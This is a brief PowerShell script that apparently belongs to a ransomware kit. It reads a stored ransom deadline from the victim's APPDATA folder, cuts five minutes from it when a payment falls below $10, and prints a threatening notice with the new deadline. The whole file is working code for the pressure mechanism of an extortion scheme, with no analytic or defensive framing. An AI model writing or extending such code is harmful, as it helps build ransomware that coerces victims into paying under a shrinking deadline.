[CmdletBinding()]
param()

$ErrorActionPreference = "Stop"

# deduct 5 minutes from the stored deadline. used for underpayment.
$df = Join-Path $env:APPDATA ".ransom_deadline"
$mf = Join-Path $env:APPDATA ".ransom_state"

if (-not (Test-Path $df) -or -not (Test-Path $mf)) {
    Write-Host "No active ransom timer on this machine."
    exit 1
}

try { $dl = [datetime]::Parse((Get-Content -Raw $df).Trim()) }
catch { Write-Host "Timer unreadable."; exit 1 }

$newDl = $dl.AddMinutes(-5)
Set-Content -LiteralPath $df -Value $newDl.ToString("o") -NoNewline

Write-Host "PAYMENT BELOW $10 - 5 MINUTES DEDUCTED."
Write-Host "New deadline: $($newDl.ToString('yyyy-MM-dd HH:mm:ss'))"